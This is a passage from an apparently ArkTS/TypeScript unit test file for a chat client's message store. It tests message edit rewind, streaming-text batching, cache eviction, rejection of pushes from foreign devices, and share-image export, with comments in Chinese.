        }, true, (): void => { stops += 1; }, (): boolean => true, (): Promise<void> => Promise.resolve());
      expect(result).assertEqual('rewound');
      expect(stops).assertEqual(1);
      expect(options[0]).assertEqual('{"requireLatestUser":true,"allowFileRestore":false}');

      let current = true;
      let abandoned = '';
      await commitMessageEditRewind<string>((): Promise<string> => Promise.reject(new Error('SESSION_RUNNING')),
        false, (): void => { current = false; }, (): boolean => current, (): Promise<void> => Promise.resolve())
        .catch((e: Error): void => { abandoned = e.message; });
      expect(abandoned).assertEqual('SESSION_RUNNING');
      let notLast = '';
      await commitMessageEditRewind<string>((opts: MessageEditRewindOptions): Promise<string> => {
        expect(JSON.stringify(opts)).assertEqual('{"requireLatestUser":true}');
        return Promise.reject(new Error('REWIND_TARGET_NOT_LATEST'));
      }, false, (): void => {}, (): boolean => true).catch((e: Error): void => { notLast = messageEditErrorKey(e); });
      expect(notLast).assertEqual('v135_edit_not_last');

      const preview = new RewindPreview();
      preview.conversationOnly = true;
      expect(messageEditRollbackHint(preview).kind).assertEqual('conversation-only');
      preview.filesChanged = ['a.ts', 'b.ts'];
      expect(`${messageEditRollbackHint(preview).kind}:${messageEditRollbackHint(preview).count}`).assertEqual('files:2');
      preview.canRewind = false;
      expect(messageEditRollbackHint(preview).kind).assertEqual('');
    });

    it('editsOnlyTheLatestVisibleUserMessageAndMergesDraftsOnce', 0, () => {
      const row = (id: string, role: string): RemoteMessage => {
        const message = new RemoteMessage();
        message.id = id;
        message.clientId = id;
        message.role = role;
        message.content = id;
        return message;
      };
      expect(lastUserMessageClientId(buildRenderItems([row('u1', 'user'), row('a1', 'assistant'),
        row('u2', 'user'), row('a2', 'assistant')]))).assertEqual('u2');

      const stash = textComposerDocument('my draft');
      // 离场后库里仍是暂存草稿：替代内容在前、暂存草稿只出现一次。
      expect(composerDocumentProjectedText(mergeMessageEditDraft(stash, stash, textComposerDocument('edited'))))
        .assertEqual('edited\n\nmy draft');
      // 重发已受理、库被清空：只恢复暂存草稿。
      expect(composerDocumentProjectedText(mergeMessageEditDraft(null, stash, null))).assertEqual('my draft');
      // 等待期间新输入的内容保留在前。
      expect(composerDocumentProjectedText(mergeMessageEditDraft(textComposerDocument('typed'), stash, null)))
        .assertEqual('typed\n\nmy draft');
    });

    it('batchesRapidTextNotificationsAndFlushesBeforeToolBoundaries', 0, () => {
      const store = new MessageStore();
      let notifications = 0;
      const unsubscribe = store.onChanged(() => {
        notifications += 1;
      });
      const firstData: Record<string, Object> = {};
      firstData['text'] = '前';
      const firstEvent: Record<string, Object> = {};
      firstEvent['type'] = 'text';
      firstEvent['data'] = firstData;
      store.handleMakerEvent('batched-text', firstEvent, 'answer-1');
      const secondData: Record<string, Object> = {};
      secondData['text'] = '进';
      const secondEvent: Record<string, Object> = {};
      secondEvent['type'] = 'text';
      secondEvent['data'] = secondData;
      store.handleMakerEvent('batched-text', secondEvent, 'answer-1');
      expect(notifications).assertEqual(0);
      expect(store.getStreaming('batched-text')?.text ?? '').assertEqual('前进');

      const toolData: Record<string, Object> = {};
      toolData['toolUseId'] = 'batch-tool';
      toolData['toolName'] = 'Read';
      const toolEvent: Record<string, Object> = {};
      toolEvent['type'] = 'tool_use';
      toolEvent['data'] = toolData;
      store.handleMakerEvent('batched-text', toolEvent, 'tool-1');
      expect(notifications).assertEqual(1);
      expect(TEXT_DELTA_BATCH_INTERVAL_MS).assertEqual(32);
      unsubscribe();
    });

    it('closesEarlierWorkImmediatelyWhenSameMillisecondProgressPushArrives', 0, () => {
      const sessionId = 'same-ms-live-session';
      const createdAt = '2026-08-10T00:00:00.000Z';
      const store = new MessageStore();

      const thinkingMessage: Record<string, Object> = {};
      thinkingMessage['id'] = 'thinking-before-progress';
      thinkingMessage['clientId'] = 'thinking-before-progress';
      thinkingMessage['sessionId'] = sessionId;
      thinkingMessage['role'] = 'thinking';
      thinkingMessage['content'] = '检查现有实现';
      thinkingMessage['createdAt'] = createdAt;
      thinkingMessage['rowid'] = 41;
      const thinkingPush: Record<string, Object> = {};
      thinkingPush['sessionId'] = sessionId;
      thinkingPush['message'] = thinkingMessage;
      store.handleSessionPush('device-1', 'local-db:messages:created', thinkingPush);

      const progressData: Record<string, Object> = {};
      progressData['text'] = '已经找到同步问题，继续修复。';
      const progressEvent: Record<string, Object> = {};
      progressEvent['type'] = 'text';
      progressEvent['data'] = progressData;
      store.handleMakerEvent(sessionId, progressEvent, 'progress-answer');

      // Desktop messages:created 实时帧不保证携带 DB rowid；与前一行同毫秒时
      // 必须保留到达顺序，不能把正文排到工作步骤前面。
      const answerMessage: Record<string, Object> = {};
      answerMessage['id'] = 'progress-answer';
      answerMessage['clientId'] = 'progress-answer';
      answerMessage['sessionId'] = sessionId;
      answerMessage['role'] = 'assistant';
      answerMessage['content'] = '已经找到同步问题，继续修复。';
      answerMessage['createdAt'] = createdAt;
      const answerPush: Record<string, Object> = {};
      answerPush['sessionId'] = sessionId;
      answerPush['message'] = answerMessage;
      store.handleSessionPush('device-1', 'local-db:messages:created', answerPush);

      const nextToolInput: Record<string, Object> = {};
      nextToolInput['description'] = '修改实时收口逻辑';
      const nextToolData: Record<string, Object> = {};
      nextToolData['toolUseId'] = 'tool-after-progress';
      nextToolData['toolName'] = 'Bash';
      nextToolData['input'] = nextToolInput;
      const nextToolEvent: Record<string, Object> = {};
      nextToolEvent['type'] = 'tool_use';
      nextToolEvent['data'] = nextToolData;
      store.handleMakerEvent(sessionId, nextToolEvent, 'next-tool-block');

      const messages = store.getMessagesWithStreaming(sessionId);
      expect(messages.length).assertEqual(3);
      expect(messages[0].id).assertEqual('thinking-before-progress');
      expect(messages[1].id).assertEqual('progress-answer');
      expect(messages[2].role).assertEqual('tool_use');
      expect(store.isSessionStreaming(sessionId)).assertEqual(true);

      const items = buildRenderItems(messages, true);
      expect(items.length).assertEqual(3);
      expect(items[0].type).assertEqual('work_group');
      expect((items[0] as RenderWorkGroupItem).isStreaming).assertEqual(false);
      expect(items[1].type).assertEqual('message');
      expect(items[2].type).assertEqual('work_group');
      expect((items[2] as RenderWorkGroupItem).isStreaming).assertEqual(true);

      const historyRow = new RemoteMessage();
      historyRow.createdAt = createdAt;
      historyRow.rowid = 41;
      const liveRow = new RemoteMessage();
      liveRow.createdAt = createdAt;
      expect(sortMessagesAsc(liveRow, historyRow)).assertEqual(0);
    });

    it('rebuildsMessageListNodesWhenTheirPresentationChanges', 0, () => {
      expect(messageListRenderNodeKey('work-a', 'work_group', true))
        .assertEqual('render:10:work_group:6:work-a:work:live');
      expect(messageListRenderNodeKey('work-a', 'work_group', false))
        .assertEqual('render:10:work_group:6:work-a:work:done');
      expect(messageListRenderNodeKey('work-a', 'work_group', true))
        .assertEqual('render:10:work_group:6:work-a:work:live');
      expect(messageListRenderNodeKey('message-a', 'message', true))
        .assertEqual('render:7:message:9:message-a');
      expect(messageListRenderNodeKey(
        'subagent-a', 'subagent_group', false, 's:7:running:0:w1'))
        .assertEqual('render:14:subagent_group:10:subagent-a:state:16:s:7:running:0:w1');
      expect(messageListRenderNodeKey(
        'subagent-a', 'subagent_group', false, 's:9:completed:0:w0'))
        .assertEqual('render:14:subagent_group:10:subagent-a:state:18:s:9:completed:0:w0');

      const todo = new RenderTodoCardItem();
      todo.type = 'todo';
      todo.key = 'todo-a';
      todo.isStreaming = true;
      const step = new RenderTodoItem();
      step.seq = 0;
      step.content = '完成实时刷新';
      step.status = 'in_progress';
      todo.todos = [step];
      const pendingTodoKey = messageListRenderNodeKey(
        todo.key, todo.type, false, messageListItemPresentationState(todo));
      step.status = 'completed';
      const completedTodoKey = messageListRenderNodeKey(
        todo.key, todo.type, false, messageListItemPresentationState(todo));
      expect(pendingTodoKey === completedTodoKey).assertEqual(false);
      expect(todo.key).assertEqual('todo-a');

      const agent = new RenderAgentTaskItem();
      agent.type = 'agent_task';
      agent.key = 'task-a';
      agent.update = new AgentTaskUpdate();
      agent.update.taskId = 'agent-a';
      agent.update.status = 'running';
      agent.update.updatedAt = '2026-08-17T10:00:00.000Z';
      const runningAgentKey = messageListRenderNodeKey(
        agent.key, agent.type, false, messageListItemPresentationState(agent));
      agent.update.status = 'completed';
      agent.update.updatedAt = '2026-08-17T10:00:01.000Z';
      const completedAgentKey = messageListRenderNodeKey(
        agent.key, agent.type, false, messageListItemPresentationState(agent));
      expect(runningAgentKey === completedAgentKey).assertEqual(false);
      expect(agent.key).assertEqual('task-a');

      const toolGroup = new RenderToolGroupItem();
      toolGroup.type = 'tool_group';
      toolGroup.key = 'tool-a';
      const tool = new RenderToolItem();
      tool.toolUseId = 'tool-a';
      tool.toolName = 'Bash';
      toolGroup.tools = [tool];
      const work = new RenderWorkGroupItem();
      work.type = 'work_group';
      work.key = 'work-a';
      work.isStreaming = true;
      work.children = [toolGroup];
      const runningWorkKey = messageListRenderNodeKey(
        work.key, work.type, true, messageListItemPresentationState(work));
      tool.hasResult = true;
      tool.resultText = 'ok';
      const settledWorkKey = messageListRenderNodeKey(
        work.key, work.type, true, messageListItemPresentationState(work));
      expect(runningWorkKey === settledWorkKey).assertEqual(false);
      expect(work.key).assertEqual('work-a');
    });

    it('keepsToolsAfterProgressTextInTheLiveWorkGroupAndPreservesTurnClock', 0, () => {
      const store = new MessageStore();
      const textData: Record<string, Object> = {};
      textData['text'] = '先汇报当前进度';
      const textEvent: Record<string, Object> = {};
      textEvent['type'] = 'text';
      textEvent['data'] = textData;
      store.handleMakerEvent('interleaved-live', textEvent, 'progress-1');
      const startedAt = store.getSessionRunStartedAt('interleaved-live');
      expect(startedAt > 0).assertEqual(true);

      const input: Record<string, Object> = {};
      input['description'] = '搜索后续实现';
      const toolData: Record<string, Object> = {};
      toolData['toolUseId'] = 'post-progress-tool';
      toolData['toolName'] = 'Bash';
      toolData['input'] = input;
      const toolEvent: Record<string, Object> = {};
      toolEvent['type'] = 'tool_use';
      toolEvent['data'] = toolData;
      store.handleMakerEvent('interleaved-live', toolEvent, 'tool-1');

      expect(store.getSessionRunStartedAt('interleaved-live')).assertEqual(startedAt);
      void store.closeSession('interleaved-live');
      expect(store.getSessionRunStartedAt('interleaved-live')).assertEqual(startedAt);
      // 离开页面只停订阅：重进首帧应仍看到进度正文和当前工具，且计时不归零。
      expect(store.getSessionRunStartedAt('interleaved-live')).assertEqual(startedAt);
      const cachedMessages = store.getMessagesWithStreaming('interleaved-live');
      expect(cachedMessages.length).assertEqual(2);
      expect(cachedMessages[0].role).assertEqual('assistant');
      expect(cachedMessages[1].role).assertEqual('tool_use');
      const items = buildRenderItems(cachedMessages, store.isSessionStreaming('interleaved-live'));
      const work = items[items.length - 1] as RenderWorkGroupItem;
      expect(work.type).assertEqual('work_group');
      expect(work.isStreaming).assertEqual(true);
      const tools = work.children[0] as RenderToolGroupItem;
      expect(tools.tools[0].toolUseId).assertEqual('post-progress-tool');

      const done: Record<string, Object> = {};
      done['type'] = 'done';
      store.handleMakerEvent('interleaved-live', done);
      expect(store.getSessionRunStartedAt('interleaved-live')).assertEqual(0);
      const completed = buildRenderItems(
        store.getMessagesWithStreaming('interleaved-live'),
        store.isSessionStreaming('interleaved-live'),
      );
      const completedWork = completed[completed.length - 1] as RenderWorkGroupItem;
      expect(completedWork.isStreaming).assertEqual(false);
    });

    it('evictsLeastRecentlyUsedInactiveMessageSessions', 0, async () => {
      const store = new MessageStore();
      for (let i = 0; i <= MAX_CACHED_MESSAGE_SESSIONS; i++) {
        const data: Record<string, Object> = {};
        data['index'] = i;
        const sessionId = `cached-session-${i}`;
        store.appendLocalSystemCard(sessionId, 'learn', data);
        await store.closeSession(sessionId);
      }
      expect(store.getMessages('cached-session-0').length).assertEqual(0);
      expect(store.getMessages(`cached-session-${MAX_CACHED_MESSAGE_SESSIONS}`).length).assertEqual(1);
    });

    it('restores the cached question before its reply at the same host timestamp', 0, () => {
      const entry = new CachedSessionMessages();
      entry.deviceId = 'device';
      entry.sessionId = 'session';
      const reply = new RemoteMessage();
      reply.id = 'reply';
      reply.role = 'assistant';
      reply.createdAt = '2026-12-10T00:00:00.000Z';
      reply.rowid = 42;
      const question = new RemoteMessage();
      question.id = 'question';
      question.role = 'user';
      question.createdAt = reply.createdAt;
      question.rowid = 41;
      entry.messages = [reply, question];
      const snapshot = serializeSessionMessageSnapshot('account', [entry]) ?? '';
      const restored = parseSessionMessageSnapshot(snapshot, 'account');
      expect(restored[0].messages.map((message: RemoteMessage): string => message.id).join(','))
        .assertEqual('question,reply');
    });

    it('roundTripsStructuredRecentMessageCacheAndStripsHeavyMediaBytes', 0, () => {
      const messages: RemoteMessage[] = [];
      for (let i = 0; i < MAX_CACHED_SESSION_MESSAGES + 2; i++) {
        const message = new RemoteMessage();
        message.id = `message-${i}`;
        message.clientId = message.id;
        message.sessionId = 'cache-session';
        message.role = 'user';
        message.createdAt = new Date(1_700_000_000_000 + i).toISOString();
        const image: Record<string, Object> = {};
        image['url'] = 'https://example.invalid/image.png';
        image['base64'] = 'very-heavy-binary';
        const content: Record<string, Object> = {};
        content['text'] = `正文 ${i}`;
        content['images'] = [image];
        message.content = content;
        messages.push(message);
      }
      const normalized = normalizeSessionCacheMessages(messages);
      expect(normalized.length).assertEqual(MAX_CACHED_SESSION_MESSAGES);
      expect(normalized[0].id).assertEqual('message-2');
      const normalizedContent = normalized[0].content as Record<string, Object>;
      const images = normalizedContent['images'] as Object[];
      const cachedImage = images[0] as Record<string, Object>;
      expect(cachedImage['url']).assertEqual('https://example.invalid/image.png');
      expect(cachedImage['base64'] === undefined).assertEqual(true);

      const entry = new CachedSessionMessages();
      entry.deviceId = 'device-1';
      entry.sessionId = 'cache-session';
      entry.updatedAt = 123;
      entry.messages = normalized;
      const serialized = serializeSessionMessageSnapshot('account-a', [entry]) ?? '';
      expect(parseSessionMessageSnapshot(serialized, 'account-b').length).assertEqual(0);
      const restored = parseSessionMessageSnapshot(serialized, 'account-a');
      expect(restored.length).assertEqual(1);
      expect(restored[0].messages.length).assertEqual(MAX_CACHED_SESSION_MESSAGES);
      expect(restored[0].messages[0].id).assertEqual('message-2');
    });

    it('keepsLiveCacheOnAuthoritativeEmptyAndCancelsDeferredClearForNewPush', 0, () => {
      expect(shouldPreserveCachedMessagesForAuthoritativeEmpty(0, true)).assertEqual(true);
      expect(shouldPreserveCachedMessagesForAuthoritativeEmpty(1, true)).assertEqual(false);
      expect(shouldDeferAuthoritativeEmptyWindow(0, true, 4, 4)).assertEqual(true);
      // messages:list 请求期间已有新权威 push：旧空响应不能重新挂起清窗。
      expect(shouldDeferAuthoritativeEmptyWindow(0, true, 4, 5)).assertEqual(false);

      const deferrals = new AuthoritativeEmptyDeferrals();
      deferrals.update('cache-live', true);
      // 空响应先到、push 后到：push 必须取消已挂起的清窗。
      deferrals.cancel('cache-live');
      expect(deferrals.consume('cache-live')).assertEqual(false);
      deferrals.update('cache-live', true);
      expect(deferrals.consume('cache-live')).assertEqual(true);
      expect(deferrals.consume('cache-live')).assertEqual(false);
    });

    it('clearsStaleCachedRowsAfterLiveTurnButKeepsLocalAndFinalProjection', 0, () => {
      const stale = new RemoteMessage();
      stale.id = 'stale-server-row';
      stale.role = 'assistant';
      stale.createdAt = '2026-08-01T00:00:01.000Z';
      const local = new RemoteMessage();
      local.id = 'custom-local-card';
      local.role = 'system';
      local.localOnly = true;
      local.createdAt = '2026-08-01T00:00:02.000Z';
      const finalProjection = new RemoteMessage();
      finalProjection.id = 'final-projection';
      finalProjection.role = 'assistant';
      finalProjection.content = '刚完成但尚未收到 DB push 的回答';
      finalProjection.createdAt = '2026-08-01T00:00:03.000Z';
      finalProjection.isStreaming = false;
      const protectedKeys = new Set<string>();
      protectedKeys.add('id:final-projection');
      const reconciled = reconcileDeferredAuthoritativeEmptyMessages(
        [stale, local, finalProjection], protectedKeys);
      expect(reconciled.length).assertEqual(2);
      expect(reconciled[0].id).assertEqual(local.id);
      expect(reconciled[1].id).assertEqual(finalProjection.id);
      expect(reconciled[1].isStreaming).assertEqual(false);
    });

    it('classifiesRetentionOnlyByAuthoritativeSourceField', 0, () => {
      // 只认权威 source；标题前缀不得用于猜测 scheduler（对齐 Mobile sessionRetention.ts）。
      const scheduler = new RemoteSession();
      scheduler.id = 's-auto';
      scheduler.source = 'scheduler';
      expect(classifySessionRetention(scheduler)).assertEqual('schedule');

      const titleOnly = new RemoteSession();
      titleOnly.id = 's-title';
      titleOnly.title = '[Schedule] 每日巡检';
      expect(classifySessionRetention(titleOnly)).assertEqual('regular');

      const manual = new RemoteSession();
      manual.id = 's-manual';
      manual.source = 'user';
      expect(classifySessionRetention(manual)).assertEqual('regular');

      // 快照缺失时保守按普通任务：宁可多驻留，也不能误回收用户任务。
      expect(classifySessionRetention(undefined)).assertEqual('regular');
    });

    it('protectsLocalWorkRowsFromMemoryEviction', 0, () => {
      const persisted = new RemoteMessage();
      persisted.id = 'db-row-1';
      expect(isProtectedMessageRow(persisted)).assertEqual(false);

      // 乐观用户消息（尚无服务端 id）、本地系统卡、流式行都不可重取。
      const optimistic = new RemoteMessage();
      optimistic.clientId = 'local-1';
      expect(isProtectedMessageRow(optimistic)).assertEqual(true);

      const systemCard = new RemoteMessage();
      systemCard.id = 'harmony-system-goal-1';
      expect(isProtectedMessageRow(systemCard)).assertEqual(true);

      const streaming = new RemoteMessage();
      streaming.id = 'streaming-assistant-1';
      expect(isProtectedMessageRow(streaming)).assertEqual(true);

      const localOnly = new RemoteMessage();
      localOnly.id = 'db-row-2';
      localOnly.localOnly = true;
      expect(isProtectedMessageRow(localOnly)).assertEqual(true);

      expect(hasProtectedMessageRow([persisted])).assertEqual(false);
      expect(hasProtectedMessageRow([persisted, optimistic])).assertEqual(true);
    });

    it('evictsRegularSessionsByLruOnlyWhenOverGlobalBudget', 0, () => {
      // 预算内不淘汰任何会话。
      const small = budgetCandidate('s-small', 100, 1000, 1, false, false);
      expect(selectRegularBudgetEvictions([small]).length).assertEqual(0);

      // 超行数预算：按 accessOrder 从最旧开始淘汰，直到回到预算内。
      const oldest = budgetCandidate('s-old', 500, 1000, 1, false, false);
      const newer = budgetCandidate('s-new', 500, 1000, 2, false, false);
      const victims = selectRegularBudgetEvictions([newer, oldest]);
      expect(victims.length).assertEqual(1);
      expect(victims[0]).assertEqual('s-old');

      // 订阅中（持有工作租约）和含本地保护行的会话整窗跳过，即使最旧。
      const leased = budgetCandidate('s-leased', 500, 1000, 0, true, false);
      const guarded = budgetCandidate('s-guarded', 500, 1000, 0, false, true);
      const evictable = budgetCandidate('s-evictable', 500, 1000, 9, false, false);
      const protectedVictims = selectRegularBudgetEvictions([leased, guarded, evictable]);
      expect(protectedVictims.length).assertEqual(1);
      expect(protectedVictims[0]).assertEqual('s-evictable');

      // 自动化任务不参与普通任务全局预算。
      const automation = budgetCandidate('s-auto', 5000, 1000, 0, false, false);
      automation.retention = 'schedule';
      expect(selectRegularBudgetEvictions([automation, small]).length).assertEqual(0);

      // 字节预算独立生效：行数很少但体积超限时同样淘汰。
      const heavy = budgetCandidate('s-heavy', 10, REGULAR_GLOBAL_MESSAGE_BYTES_BUDGET, 1, false, false);
      const light = budgetCandidate('s-light', 10, 4096, 2, false, false);
      const byteVictims = selectRegularBudgetEvictions([heavy, light]);
      expect(byteVictims.length).assertEqual(1);
      expect(byteVictims[0]).assertEqual('s-heavy');
    });

    it('keepsProtectedRowsWhenTrimmingTheTailWindowAndPreservesOrder', 0, () => {
      const rows: RemoteMessage[] = [];
      for (let i = 0; i < 5; i++) {
        const row = new RemoteMessage();
        row.id = `db-${i}`;
        rows.push(row);
      }
      // 中间插一条乐观消息：裁剪后必须保留，且相对顺序不变。
      const optimistic = new RemoteMessage();
      optimistic.clientId = 'pending-send';
      rows.splice(2, 0, optimistic);

      const trimmed = trimMessageWindow(rows, 3);
      expect(trimmed.length).assertEqual(3);
      // 保护行保留 + 最新的两条服务端行。
      expect(trimmed[0].clientId).assertEqual('pending-send');
      expect(trimmed[1].id).assertEqual('db-3');
      expect(trimmed[2].id).assertEqual('db-4');

      // 未超限时原样返回副本。
      expect(trimMessageWindow(rows, 99).length).assertEqual(rows.length);

      // 保护行多于上限时允许略超：数据安全优先于精确条数。
      const allProtected: RemoteMessage[] = [];
      for (let i = 0; i < 4; i++) {
        const row = new RemoteMessage();
        row.id = `streaming-${i}`;
        allProtected.push(row);
      }
      expect(trimMessageWindow(allProtected, 2).length).assertEqual(4);
    });

    it('rejectsRealtimePushFromAForeignDevice', 0, () => {
      // 未归属会话的首个 push 可接受（push 可能早于历史加载）。
      expect(pushAuthorityAccepted('device-a', '', '')).assertEqual(true);
      // 订阅设备优先：迟到的 B 帧不得写进当前订阅 A 的窗口。
      expect(pushAuthorityAccepted('device-a', 'device-a', 'device-a')).assertEqual(true);
      expect(pushAuthorityAccepted('device-b', 'device-a', 'device-a')).assertEqual(false);
      // 无订阅但有缓存归属：后台会话仍接收自己设备的更新，拒绝其它设备。
      expect(pushAuthorityAccepted('device-a', '', 'device-a')).assertEqual(true);
      expect(pushAuthorityAccepted('device-b', '', 'device-a')).assertEqual(false);
      // 无法归因的帧一律丢弃。
      expect(pushAuthorityAccepted('', 'device-a', 'device-a')).assertEqual(false);
    });

    it('dropsForeignDevicePushInsteadOfWritingTheCurrentWindow', 0, () => {
      const store = new MessageStore();
      const own: Record<string, Object> = {};
      own['id'] = 'row-a';
      own['clientId'] = 'row-a';
      own['role'] = 'assistant';
      own['content'] = 'A 设备的内容';
      const ownPush: Record<string, Object> = {};
      ownPush['sessionId'] = 'fence-session';
      ownPush['message'] = own;
      store.handleSessionPush('device-a', 'local-db:messages:created', ownPush);
      expect(store.getMessages('fence-session').length).assertEqual(1);

      // 另一台设备的帧携带同一 sessionId：必须被丢弃，不得进入窗口。
      const foreign: Record<string, Object> = {};
      foreign['id'] = 'row-b';
      foreign['clientId'] = 'row-b';
      foreign['role'] = 'assistant';
      foreign['content'] = 'B 设备的内容';
      const foreignPush: Record<string, Object> = {};
      foreignPush['sessionId'] = 'fence-session';
      foreignPush['message'] = foreign;
      store.handleSessionPush('device-b', 'local-db:messages:created', foreignPush);

      const rows = store.getMessages('fence-session');
      expect(rows.length).assertEqual(1);
      expect(rows[0].id).assertEqual('row-a');
    });

    it('compactsTheTailWindowOnLeaveWithoutDroppingLocalWork', 0, async () => {
      const store = new MessageStore();
      const sessionId = 'compact-session';
      // 120 条已落库行 + 1 条乐观消息：离开后压回 80 行尾窗，乐观消息必须保留。
      for (let i = 0; i < 120; i++) {
        const row: Record<string, Object> = {};
        row['id'] = `db-${i}`;
        row['clientId'] = `db-${i}`;
        row['role'] = 'assistant';
        row['content'] = `第 ${i} 条`;
        row['createdAt'] = `2026-08-20T10:${(i % 60).toString().padStart(2, '0')}:00.000Z`;
        const push: Record<string, Object> = {};
        push['sessionId'] = sessionId;
        push['message'] = row;
        store.handleSessionPush('device-a', 'local-db:messages:created', push);
      }
      expect(store.getMessages(sessionId).length).assertEqual(120);

      await store.closeSession(sessionId);
      const kept = store.getMessages(sessionId);
      // 压回默认尾窗，不再保留全部已上翻历史。
      expect(kept.length).assertEqual(80);
      // 保留的是最新的一段，且仍可从权威历史继续回填。
      expect(kept[kept.length - 1].id).assertEqual('db-119');
      expect(store.hasMore(sessionId)).assertEqual(true);
    });

    it('degradesSecurityObservabilitySafelyAndNeverBlocksAuth', 0, () => {
      const adapter = new SecurityObservabilityAdapter();
      // 缺 SDK：所有调用都是安全 no-op，不抛异常、不阻断登录与退出。
      expect(adapter.isActive()).assertEqual(false);
      adapter.bindUser('user-1');
      adapter.clearUser();
      expect(adapter.isActive()).assertEqual(false);

      const sink = new RecordingObservabilitySink();
      const bound = sink.bound;

      // SDK 存在但当前区域不启用：仍然不上报。
      adapter.configure(sink, false);
      expect(adapter.isActive()).assertEqual(false);
      adapter.bindUser('user-1');
      expect(bound.length).assertEqual(0);

      // 启用后正常绑定；两端空白会被裁掉。
      adapter.configure(sink, true);
      expect(adapter.isActive()).assertEqual(true);
      adapter.bindUser('  user-1  ');
      expect(bound.length).assertEqual(1);
      expect(bound[0]).assertEqual('user-1');

      // 空 userId 等价于清空，避免把空串当合法身份写进去。
      adapter.bindUser('   ');
      expect(sink.cleared).assertEqual(1);
      expect(bound.length).assertEqual(1);

      // 登出清空。
      adapter.clearUser();
      expect(sink.cleared).assertEqual(2);

      // sink 抛异常时必须吞掉：观测失败不能影响认证流程。
      adapter.configure(new ThrowingObservabilitySink(), true);
      adapter.bindUser('user-2');
      adapter.clearUser();
      expect(adapter.isActive()).assertEqual(true);
    });

    it('splitsShareSegmentsIdenticallyForPreviewAndExport', 0, () => {
      // 单段：全部内容一张图。
      expect(shareSegmentStartIndices(5, 1).length).assertEqual(1);
      expect(shareSegmentStartIndices(5, 1)[0]).assertEqual(0);

      // 均分：10 项分 2 段 → [0, 5]。
      const two = shareSegmentStartIndices(10, 2);
      expect(two.length).assertEqual(2);
      expect(two[0]).assertEqual(0);
      expect(two[1]).assertEqual(5);

      // 不能整除时向上取整，最后一段更短，且不产生空段。
      const three = shareSegmentStartIndices(7, 3);
      expect(three.length).assertEqual(3);
      expect(three[0]).assertEqual(0);
      expect(three[1]).assertEqual(3);
      expect(three[2]).assertEqual(6);

      // 段数大于项数时不产生超出项数的起点（否则预览会多出空白图）。
      const sparse = shareSegmentStartIndices(2, 5);
      expect(sparse.length).assertEqual(2);
      expect(sparse[1]).assertEqual(1);

      // 边界输入安全返回空。
      expect(shareSegmentStartIndices(0, 3).length).assertEqual(0);
      expect(shareSegmentStartIndices(5, 0).length).assertEqual(0);
    });

    it('packsMeasuredShareItemsWithoutClippingLongCards', 0, () => {
      // 每段 100px，垂直 padding 10px、项间距 5px：前两项刚好同段，第三项另起。
      const starts = shareSegmentStartIndicesByHeight([30, 40, 45], 100, 10, 5);
      expect(starts.length).assertEqual(2);
      expect(starts[0]).assertEqual(0);
      expect(starts[1]).assertEqual(2);

      // 单卡连同上下 padding 已超过上限时必须显式失败，不能让 builder 静默裁正文。
      expect(shareSegmentStartIndicesByHeight([81], 100, 10, 5).length).assertEqual(0);
      // 尾部“仅包含当前展开内容”提示也必须计入最后一段预算。
      expect(shareSegmentStartIndicesByHeight([70], 100, 10, 5, 11).length).assertEqual(0);
      expect(shareSegmentStartIndicesByHeight([0], 100, 10, 5).length).assertEqual(0);
    });

    it('releasesShareResourcesOnEveryExitPathIdempotently', 0, () => {
      const flow = new ShareFlowState();
      expect(flow.currentStage()).assertEqual(SHARE_STAGE_IDLE);
      expect(shareFlowBusy(SHARE_STAGE_IDLE)).assertEqual(false);

      const generation = flow.begin();
      expect(flow.currentStage()).assertEqual(SHARE_STAGE_RENDERING);
      expect(shareFlowBusy(flow.currentStage())).assertEqual(true);
      flow.resources().noteBitmap('bitmap-1');
      flow.resources().noteFile('/cache/a.png');
      flow.resources().notePanelSubscribed(true);
      // 同一句柄重复登记不产生重复释放。
      flow.resources().noteBitmap('bitmap-1');
      expect(flow.resources().pendingBitmaps().length).assertEqual(1);

      expect(flow.settlePreview(generation)).assertEqual(true);
      expect(flow.currentStage()).assertEqual(SHARE_STAGE_PREVIEW);

      // 取消：交出全部资源，并推进代次让在途结果作废。
      const release = flow.finish();
      expect(release.bitmaps.length).assertEqual(1);
      expect(release.files[0]).assertEqual('/cache/a.png');
      expect(release.unsubscribePanel).assertEqual(true);
      expect(flow.currentStage()).assertEqual(SHARE_STAGE_IDLE);
      expect(flow.isCurrent(generation)).assertEqual(false);

      // 幂等：重复结束不再返回资源，也不会二次释放。
      expect(flow.finish().isEmpty()).assertEqual(true);
      expect(flow.resources().isEmpty()).assertEqual(true);

      // 过期代次的异步结果不得推进状态。
      expect(flow.settlePreview(generation)).assertEqual(false);
      expect(flow.settleSharing(generation)).assertEqual(false);
      expect(flow.fail(generation, 'stale').isEmpty()).assertEqual(true);
    });

    it('keepsShareErrorForRetryAndGuardsStageOrder', 0, () => {
      const flow = new ShareFlowState();
      const generation = flow.begin();
      flow.resources().noteFile('/cache/partial.png');

      // 失败：释放资源但保留错误信息供重试入口显示。
      const release = flow.fail(generation, '截图尺寸超出设备上限');
      expect(release.files.length).assertEqual(1);
      expect(flow.currentStage()).assertEqual(SHARE_STAGE_FAILED);
      expect(flow.error()).assertEqual('截图尺寸超出设备上限');
      expect(shareFlowBusy(SHARE_STAGE_FAILED)).assertEqual(false);

      // 重试是新一轮：代次推进、错误清空。
      const retry = flow.begin();
      expect(retry === generation).assertEqual(false);
      expect(flow.error()).assertEqual('');

      // 未经预览不得直接进入分享阶段。
      expect(flow.settleSharing(retry)).assertEqual(false);
      expect(flow.settlePreview(retry)).assertEqual(true);
      expect(flow.settleSharing(retry)).assertEqual(true);
      expect(flow.currentStage()).assertEqual(SHARE_STAGE_SHARING);
      expect(shareFlowBusy(flow.currentStage())).assertEqual(true);
    });

    it('freezesShareProjectionToWhatTheUserCanActuallySee', 0, () => {
      const user = new RenderMessageItem();
      user.type = 'message';
      user.key = 'm-user';
      user.kind = 'user';
      user.body = '第一行\n第二行\n第三行\n第四行';

      const answer = new RenderMessageItem();
      answer.type = 'message';
      answer.key = 'm-answer';
      answer.kind = 'assistant';
      answer.body = '这是回复正文';

      // 合成输入不进导出。
      const hidden = new RenderMessageItem();
      hidden.type = 'message';
      hidden.key = 'm-hidden';
      hidden.kind = 'user';
      hidden.body = '合成触发';
      hidden.hidden = true;

      // 错误消息含内部详情，不导出。
      const errorRow = new RenderMessageItem();
      errorRow.type = 'message';
      errorRow.key = 'm-error';
      errorRow.kind = 'error';
      errorRow.body = '/Users/someone/secret/path 失败';

      const collapsedWork = new RenderWorkGroupItem();
      collapsedWork.type = 'work_group';
      collapsedWork.key = 'w-collapsed';

      const expandedWork = new RenderWorkGroupItem();
      expandedWork.type = 'work_group';
